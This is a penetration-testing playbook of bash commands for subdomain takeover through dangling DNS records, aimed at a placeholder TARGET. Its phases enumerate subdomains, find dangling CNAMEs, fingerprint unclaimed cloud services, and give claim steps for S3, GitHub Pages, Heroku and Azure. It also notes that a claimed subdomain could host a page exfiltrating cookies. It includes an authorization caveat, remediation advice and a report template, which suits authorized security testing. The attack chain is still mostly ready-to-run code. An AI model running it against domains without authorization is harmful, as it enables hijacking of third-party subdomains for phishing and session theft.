# Subdomain Takeover via Dangling DNS

## Overview
Subdomain takeover occurs when a DNS record (typically a CNAME) points to an external service that has been deprovisioned, allowing an attacker to claim the resource and serve content on the victim's subdomain. This vulnerability can be leveraged for phishing, credential theft, cookie hijacking (if parent domain cookies are scoped broadly), and reputation damage. This playbook covers end-to-end enumeration, fingerprinting, claim, and verification.

## Prerequisites

```bash
# Tools and setup needed
subfinder -version
amass -version
dnsx -version
httpx -version
nuclei -version
dig -v 2>&1 | head -1
host -V 2>&1 | head -1
curl --version | head -1
pip install dnsrecon
```

---

## Phase 1: Subdomain Enumeration

```bash
# Passive subdomain enumeration with subfinder
subfinder -d TARGET -all -silent | tee /workspace/output/TARGET_subdomains_subfinder.txt

# Amass passive enumeration for broader coverage
amass enum -passive -d TARGET -o /workspace/output/TARGET_subdomains_amass.txt

# Merge and deduplicate results
cat /workspace/output/TARGET_subdomains_subfinder.txt \
    /workspace/output/TARGET_subdomains_amass.txt \
  | sort -u | tee /workspace/output/TARGET_subdomains_all.txt

# Active brute-force with common subdomain wordlist
ffuf -u "https://FUZZ.TARGET" \
  -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -mc 200,301,302,403 \
  -o /workspace/output/TARGET_subdomains_brute.json

# Certificate transparency log search
curl -s "https://crt.sh/?q=%25.TARGET&output=json" | \
  python3 -c "import sys,json;[print(e['name_value']) for e in json.load(sys.stdin)]" | \
  sort -u | tee /workspace/output/TARGET_subdomains_ct.txt

# Merge brute-force results into master list
cat /workspace/output/TARGET_subdomains_ct.txt >> /workspace/output/TARGET_subdomains_all.txt
sort -u -o /workspace/output/TARGET_subdomains_all.txt /workspace/output/TARGET_subdomains_all.txt

echo "[*] Total unique subdomains: $(wc -l < /workspace/output/TARGET_subdomains_all.txt)"
```

---

## Phase 2: CNAME Record Analysis

```bash
# Resolve CNAME records for all discovered subdomains
dnsx -l /workspace/output/TARGET_subdomains_all.txt -cname -resp -silent | \
  tee /workspace/output/TARGET_cname_records.txt

# Filter subdomains that have CNAME pointing to external services
cat /workspace/output/TARGET_cname_records.txt | \
  grep -v "TARGET" | \
  tee /workspace/output/TARGET_external_cnames.txt

# Manual dig for detailed analysis on suspicious subdomains
while read sub; do
  CNAME=$(dig +short CNAME "$sub" 2>/dev/null)
  A_RECORD=$(dig +short A "$sub" 2>/dev/null)
  if [ -n "$CNAME" ]; then
    # Check if CNAME target resolves
    CNAME_RESOLVES=$(dig +short A "$CNAME" 2>/dev/null)
    if [ -z "$CNAME_RESOLVES" ]; then
      echo "DANGLING: $sub -> $CNAME (NXDOMAIN)" | tee -a /workspace/output/TARGET_dangling_cnames.txt
    else
      echo "ACTIVE: $sub -> $CNAME -> $CNAME_RESOLVES"
    fi
  fi
done < /workspace/output/TARGET_subdomains_all.txt

# Check for NXDOMAIN responses indicating deprovisioned services
dnsx -l /workspace/output/TARGET_subdomains_all.txt -rcode noerror,nxdomain -resp -silent | \
  grep "NXDOMAIN" | tee -a /workspace/output/TARGET_nxdomain_subs.txt
```

---

## Phase 3: Fingerprint Cloud Provider & Detect Takeover Opportunity

```bash
# HTTP probe to identify error pages from unclaimed services
httpx -l /workspace/output/TARGET_subdomains_all.txt -title -status-code -follow-redirects -silent | \
  tee /workspace/output/TARGET_httpx_probe.txt

# Known fingerprints for takeover-vulnerable services
# AWS S3: "NoSuchBucket"
# Azure: "404 Web Site not found"
# Heroku: "No such app"  / "herokucdn.com/error-pages"
# GitHub Pages: "There isn't a GitHub Pages site here"
# Shopify: "Sorry, this shop is currently unavailable"
# Pantheon: "404 error unknown site"
# Fastly: "Fastly error: unknown domain"
# Surge.sh: "project not found"
# Tumblr: "There's nothing here"
# Ghost: "The thing you were looking for is no longer here"

# Automated fingerprint scanning
while read sub; do
  BODY=$(curl -s -L -m 10 "http://$sub" 2>/dev/null)
  if echo "$BODY" | grep -qi "NoSuchBucket"; then
    echo "S3_TAKEOVER: $sub" | tee -a /workspace/output/TARGET_takeover_candidates.txt
  elif echo "$BODY" | grep -qi "No such app"; then
    echo "HEROKU_TAKEOVER: $sub" | tee -a /workspace/output/TARGET_takeover_candidates.txt
  elif echo "$BODY" | grep -qi "There isn't a GitHub Pages site here"; then
    echo "GITHUB_PAGES_TAKEOVER: $sub" | tee -a /workspace/output/TARGET_takeover_candidates.txt
  elif echo "$BODY" | grep -qi "404 Web Site not found"; then
    echo "AZURE_TAKEOVER: $sub" | tee -a /workspace/output/TARGET_takeover_candidates.txt
  elif echo "$BODY" | grep -qi "Sorry, this shop is currently unavailable"; then
    echo "SHOPIFY_TAKEOVER: $sub" | tee -a /workspace/output/TARGET_takeover_candidates.txt
  elif echo "$BODY" | grep -qi "Fastly error: unknown domain"; then
    echo "FASTLY_TAKEOVER: $sub" | tee -a /workspace/output/TARGET_takeover_candidates.txt
  elif echo "$BODY" | grep -qi "project not found"; then
    echo "SURGE_TAKEOVER: $sub" | tee -a /workspace/output/TARGET_takeover_candidates.txt
  elif echo "$BODY" | grep -qi "There's nothing here\|is no longer here"; then
    echo "TUMBLR_GHOST_TAKEOVER: $sub" | tee -a /workspace/output/TARGET_takeover_candidates.txt
  fi
done < /workspace/output/TARGET_subdomains_all.txt

# Nuclei scan for known takeover signatures
nuclei -l /workspace/output/TARGET_subdomains_all.txt \
  -t /root/nuclei-templates/http/takeovers/ \
  -o /workspace/output/TARGET_nuclei_takeover.txt

echo "[*] Takeover candidates:"
cat /workspace/output/TARGET_takeover_candidates.txt
```

---

## Phase 4: Attempt Claim on Vulnerable Service

```bash
# IMPORTANT: Only proceed with explicit authorization in scope.
# The claim process varies per provider:

# --- AWS S3 Bucket Takeover ---
# If CNAME points to <bucket>.s3.amazonaws.com and bucket doesn't exist:
# aws s3 mb s3://<bucket-name> --region us-east-1
# echo "<h1>Subdomain Takeover PoC</h1>" > index.html
# aws s3 cp index.html s3://<bucket-name>/index.html --acl public-read
# aws s3 website s3://<bucket-name> --index-document index.html

# --- GitHub Pages Takeover ---
# If CNAME points to <org>.github.io and repo doesn't exist:
# 1. Create repository named <org>.github.io (or matching repo name)
# 2. Add CNAME file with the subdomain value
# echo "vulnerable-sub.TARGET" > CNAME
# git add CNAME && git commit -m "takeover PoC" && git push

# --- Heroku Takeover ---
# If CNAME points to <app>.herokuapp.com and app doesn't exist:
# heroku create <app-name>
# echo "<h1>Subdomain Takeover PoC</h1>" > index.html
# git init && git add . && git commit -m "poc" && git push heroku main

# --- Azure Takeover ---
# If CNAME points to <name>.azurewebsites.net and site is unclaimed:
# az webapp create --resource-group myRG --plan myPlan --name <name>

# --- Verification after claim ---
# Confirm subdomain now resolves to your controlled content
curl -s "http://vulnerable-sub.TARGET" | head -20
dig +short "vulnerable-sub.TARGET"
```

---

## Phase 5: Verify Takeover & Assess Impact

```bash
# Verify the subdomain now serves your content
curl -s -I "http://vulnerable-sub.TARGET" | tee /workspace/output/TARGET_takeover_verify_headers.txt
curl -s "http://vulnerable-sub.TARGET" | tee /workspace/output/TARGET_takeover_verify_body.txt

# Check if parent domain cookies are accessible (cookie scope attack)
# If TARGET sets cookies with Domain=.TARGET, the taken-over subdomain can read them
curl -s -v "https://TARGET/login" 2>&1 | grep -i "set-cookie" | grep -i "domain=" | \
  tee /workspace/output/TARGET_cookie_scope.txt

# If cookies are scoped to .TARGET, the takeover enables session hijacking:
# Host a page on the claimed subdomain that exfiltrates document.cookie

# Check for wildcard DNS that might indicate broader exposure
dig +short "*.TARGET" | tee /workspace/output/TARGET_wildcard_dns.txt
dig +short "random-nonexistent-12345.TARGET" | tee -a /workspace/output/TARGET_wildcard_dns.txt

# Screenshot the taken-over subdomain for evidence
# (using httpx screenshot capability or cutycapt)
httpx -l /workspace/output/TARGET_takeover_candidates.txt -screenshot -screenshot-timeout 10 \
  -o /workspace/output/TARGET_takeover_screenshots/

# Document the full attack chain
echo "=== Takeover Chain ===" > /workspace/output/TARGET_takeover_chain.txt
echo "1. Subdomain: vulnerable-sub.TARGET" >> /workspace/output/TARGET_takeover_chain.txt
echo "2. CNAME: <dangling-target>" >> /workspace/output/TARGET_takeover_chain.txt
echo "3. Provider: <provider>" >> /workspace/output/TARGET_takeover_chain.txt
echo "4. Claim method: <method used>" >> /workspace/output/TARGET_takeover_chain.txt
echo "5. Impact: Content injection, cookie theft, phishing" >> /workspace/output/TARGET_takeover_chain.txt
```

---

## Phase 6: Automated Scanning & Continuous Monitoring

```bash
# Use subjack for automated takeover detection
subjack -w /workspace/output/TARGET_subdomains_all.txt -t 100 -timeout 30 -ssl \
  -c /opt/subjack/fingerprints.json -v | tee /workspace/output/TARGET_subjack_results.txt

# Use can-i-take-over-xyz database for reference
# https://github.com/EdOverflow/can-i-take-over-xyz

# Nuclei with comprehensive takeover templates
nuclei -l /workspace/output/TARGET_subdomains_all.txt \
  -t /root/nuclei-templates/http/takeovers/ \
  -severity info,low,medium,high,critical \
  -o /workspace/output/TARGET_nuclei_takeover_full.txt

# Monitor for new dangling records over time
# Save current state and diff on next run
cp /workspace/output/TARGET_cname_records.txt /workspace/output/TARGET_cname_baseline.txt
# On subsequent runs:
# diff /workspace/output/TARGET_cname_baseline.txt /workspace/output/TARGET_cname_records.txt
```

---

## Report Template

```
Target: TARGET
Assessment Date: <DATE>
Vulnerability: Subdomain Takeover via Dangling DNS
Severity: High
Affected Subdomain: <subdomain.TARGET>
CNAME Record: <dangling-cname-target>
Cloud Provider: <S3 / Azure / Heroku / GitHub Pages / etc.>
Evidence:
  - /workspace/output/TARGET_dangling_cnames.txt (dangling CNAME records)
  - /workspace/output/TARGET_takeover_candidates.txt (fingerprinted candidates)
  - /workspace/output/TARGET_takeover_verify_body.txt (proof of control)
  - /workspace/output/TARGET_nuclei_takeover.txt (nuclei scan results)
Impact:
  - Attacker can serve arbitrary content on victim's subdomain
  - Cookie theft if parent domain cookies scoped to .TARGET
  - Phishing with high-trust victim domain
Remediation:
  - Remove stale DNS CNAME records pointing to deprovisioned services
  - Implement DNS record monitoring and alerting for NXDOMAIN CNAMEs
  - Scope cookies to specific subdomains, not the entire parent domain
  - Audit cloud resource provisioning/deprovisioning process
```
